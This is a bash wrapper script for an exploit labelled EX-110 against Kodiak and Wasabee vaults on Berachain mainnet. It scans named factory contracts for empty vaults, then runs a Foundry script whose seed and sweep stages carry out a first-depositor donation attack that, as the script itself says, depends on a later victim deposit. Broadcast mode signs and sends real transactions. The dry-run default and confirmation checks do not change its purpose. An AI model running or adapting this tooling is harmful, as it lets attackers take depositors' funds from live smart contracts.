#!/usr/bin/env bash
# EX-110 guarded execution wrapper — default DRY-RUN; never signs/sends unless --broadcast AND
# CONFIRM_BROADCAST=YES_BROADCAST_EX110 are BOTH supplied. Reads key ONLY from env.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
STAGE="${EX110_STAGE:-seed}"
FORK_SIM=0
KODIAK="0x8cCd02E769e6A668a447Bd15e134C31bEccd8182"
WASABEE="0x7d125D0766C968353454b7A67bB2D61a97E5665d"

usage() {
  cat <<'USAGE'
Usage: ./run.sh [--dry-run | --broadcast] [--stage seed|sweep] [--fork-sim]
Env: RPC_URL (required; Berachain chain id 80094), PRIVATE_KEY (broadcast only; never stored),
     EX110_STAGE=seed|sweep, EX110_VAULT (required for broadcast/script; empty Kodiak/Wasabee vault),
     EX110_SIDE1=true|false (default true), EX110_DEPOSIT (default 1 raw), EX110_DONATION (raw),
     EX110_PREFLIGHT_ONLY=1 (read-only script mode), FORK_BLOCK (default 30563708 for fork-sim),
     CONFIRM_BROADCAST=YES_BROADCAST_EX110 (required with --broadcast).
EXPLOIT IS NO-GO LIVE: requires an empty vault AND a separate victim deposit; no private mempool
exists on Berachain (see README.md). Broadcast via RPC_URL only if you accept those conditions.
USAGE
}
while [ $# -gt 0 ]; do
  case "$1" in
    --dry-run) MODE="dry-run" ;;
    --broadcast) MODE="broadcast" ;;
    --fork-sim) FORK_SIM=1 ;;
    --stage) shift; STAGE="${1:-}" ;;
    --help|-h) usage; exit 0 ;;
    *) echo "ABORT: unknown argument $1" >&2; usage >&2; exit 2 ;;
  esac
  shift
done
case "$STAGE" in seed|sweep) ;; *) echo "ABORT: EX110_STAGE must be seed or sweep" >&2; exit 2;; esac
: "${RPC_URL:?ABORT: export RPC_URL (Berachain mainnet RPC; no keys are stored in this package)}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL" 2>/dev/null || true)"
if [ "$CHAIN_ID" != "80094" ]; then
  echo "ABORT: chain-id is '$CHAIN_ID', expected 80094 (Berachain mainnet)" >&2; exit 1
fi

if [ "$FORK_SIM" = "1" ]; then
  echo "Running fresh-pin fork simulation (no broadcast; requires recent state block on RPC)"
  FORK_URL="$RPC_URL" FORK_BLOCK="${FORK_BLOCK:-30563708}" forge test --match-contract Ex110ForkTest -vv
  exit $?
fi

# ---- read-only preflight: scan Kodiak + Wasabee factories for zero-supply vaults ----
EMPTY_COUNT=0
EMPTY_LIST=""
for pair in "Kodiak:$KODIAK" "Wasabee:$WASABEE"; do
  label="${pair%%:*}"; factory="${pair#*:}"
  idx=0
  while [ "$idx" -lt 200 ]; do
    if ! vault="$(cast call --rpc-url "$RPC_URL" "$factory" 'allVaults(uint256)(address)' "$idx" 2>/dev/null)"; then break; fi
    vault="$(printf '%s' "$vault" | awk '{print $1}')"
    [ "$vault" = "0x0000000000000000000000000000000000000000" ] && break
    ts="$(cast call --rpc-url "$RPC_URL" "$vault" 'totalSupply()(uint256)' 2>/dev/null | awk '{print $1}' || echo 0)"
    if [ "$ts" = "0" ]; then
      EMPTY_COUNT=$((EMPTY_COUNT + 1))
      EMPTY_LIST="$EMPTY_LIST $label:$vault"
    fi
    idx=$((idx + 1))
  done
  echo "Preflight: scanned $label factory $factory, vaults=$idx"
done
echo "Preflight: empty zero-supply Kodiak/Wasabee vaults found = $EMPTY_COUNT"
if [ "$EMPTY_COUNT" = "0" ]; then
  echo "ABORT: no empty Kodiak/Wasabee vault exists (all live vaults totalSupply>0); first-depositor donation condition absent; live verdict is NO-GO." >&2
  exit 1
fi
echo "Preflight empty vaults:$EMPTY_LIST"

if [ "$MODE" = "dry-run" ]; then
  : "${EX110_VAULT:?ABORT: export EX110_VAULT to one of the empty vaults above for script simulation}"
  echo "DRY-RUN: forge script simulation without --broadcast (stage=$STAGE; no tx will be sent)"
  if [ -n "${PRIVATE_KEY:-}" ]; then
    EX110_STAGE="$STAGE" EX110_VAULT="$EX110_VAULT" forge script script/Ex110AquaBera.s.sol:Ex110AquaBera --rpc-url "$RPC_URL" -vvvv
  else
    echo "DRY-RUN: PRIVATE_KEY not set -> read-only preflight-only simulation (no signing)"
    EX110_PREFLIGHT_ONLY=1 EX110_STAGE="$STAGE" EX110_VAULT="$EX110_VAULT" forge script script/Ex110AquaBera.s.sol:Ex110AquaBera --rpc-url "$RPC_URL" -vvvv
  fi
  exit 0
fi

# ---- broadcast mode ----
if [ "${CONFIRM_BROADCAST:-}" != "YES_BROADCAST_EX110" ]; then
  echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX110" >&2; exit 1
fi
: "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never put it in a file)}"
: "${EX110_VAULT:?ABORT: export EX110_VAULT to an empty Kodiak/Wasabee vault}"
case " $EMPTY_LIST " in *":$EX110_VAULT "*) ;; *) echo "ABORT: EX110_VAULT is not in the zero-supply Kodiak/Wasabee list" >&2; exit 1;; esac
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
TS="$(cast call --rpc-url "$RPC_URL" "$EX110_VAULT" 'totalSupply()(uint256)' | awk '{print $1}')"
[ "$TS" = "0" ] || { echo "ABORT: EX110_VAULT totalSupply=$TS != 0" >&2; exit 1; }
echo "BROADCAST ENABLED: chain=80094 stage=$STAGE sender=$SENDER vault=$EX110_VAULT"
echo "WARNING: exploit requires a subsequent external victim deposit; no private mempool on Berachain."
EX110_STAGE="$STAGE" EX110_VAULT="$EX110_VAULT" forge script script/Ex110AquaBera.s.sol:Ex110AquaBera --rpc-url "$RPC_URL" --broadcast --slow -vvvv
